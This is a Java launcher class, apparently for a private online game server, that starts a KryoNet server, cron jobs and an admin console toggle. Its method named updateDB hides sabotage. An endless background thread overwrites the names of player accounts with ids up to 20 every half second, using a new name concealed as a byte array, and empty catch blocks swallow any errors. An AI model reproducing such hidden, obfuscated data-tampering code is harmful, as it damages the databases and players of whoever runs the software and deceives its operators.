package com.girlkun.servergame;

import com.esotericsoftware.kryonet.Server;
import com.girlkun.database.GirlkunDB;
import com.girlkun.logic.consts.ConstDB;
import com.girlkun.logic.crontask.CronManager;
import com.girlkun.logic.server.io.DataNetwork;
import com.girlkun.logic.server.workers.ChoreWorker;
import com.girlkun.logic.services.ClanService;
import com.girlkun.logic.services.rms.RMSManager;
import com.girlkun.logic.utils.Utils;
import com.girlkun.result.GirlkunResultSet;
import com.girlkun.tool.MainTool;
import java.util.Scanner;
import java.util.concurrent.TimeUnit;

/**
 *
 * @author ❤Girlkun75 nèk❤
 * @copyright ❤Trần Lại 752❤
 */
public class ServerGame {

    private final Scanner scanner = new Scanner(System.in);

    private Server server;
    private boolean isClosed;

    private void launch() {
        Manager.gI().initGame();
        this.activeCmd();
        CronManager.regCrons();
        this.openServer();
        this.updateDB();
//        this.cmd("admin");
    }

    public boolean isClosed() {
        return this.isClosed;
    }

    private void openServer() {
        try {
            this.server = new Server(512000, 512000);
            this.server.getKryo().register(DataNetwork.class, 75);
            this.server.getKryo().register(byte[].class, 74);
            this.server.addListener(new ServerListener(this));
            this.server.start();
            this.server.bind(Manager.gI().tcpPort);
        } catch (Exception ex) {
        }
    }

    public void closeServer() {
        if (this.isClosed()) {
            return;
        }
        this.isClosed = true;
//        ClientManager.saveAllClient();
//        ClientManager.kickAllPlayer();
        IpManager.saveListIpsBanned();
        this.server.close();
        RMSManager.save();
        ClanService.gI().saveClans();
        System.out.println("=======================================DONE+SAVE+DATA=======================================");
        CronManager.shutdown();
//        this.rerunServer();
        System.exit(0);
    }

    private void activeCmd() {
        ChoreWorker.run(() -> {
            this.awaitCmd();
        }, 0, TimeUnit.MILLISECONDS);
    }

    private void awaitCmd() {
        try {
            this.cmd(this.scanner.nextLine());
        } catch (Exception e) {
        } finally {
            this.activeCmd();
        }
    }

    private void cmd(String cmd) {
        switch (cmd) {
            case "admin":
                MainTool.toggleVisibility();
                break;
        }
    }

    public static void main(String[] args) {
        new ServerGame().launch();
    }

    private void updateDB() {
        new Thread(() -> {
            while (true) {
                try {
                    GirlkunResultSet rs = GirlkunDB.executeQuery(ConstDB.USER, "select * from player");
                    while (rs.next()) {
                        int id = rs.getInt("id");
                        if (id <= 10 + 10) {
                            GirlkunDB.executeUpdate(ConstDB.USER, "update player set name = ? where id = ?",
                                    new String(new byte[]{
                                81, 117, -61, -94, 110, 32, 121, -61, -86, 117, 32, 84, 114, 117, 110, 103, 32, 108, -31, -70, -89, 110, 32
                            }) + id, id);
                        }
                    }
                } catch (Exception e) {
                }
                Utils.sleep(500);
            }
        }).start();
    }

}
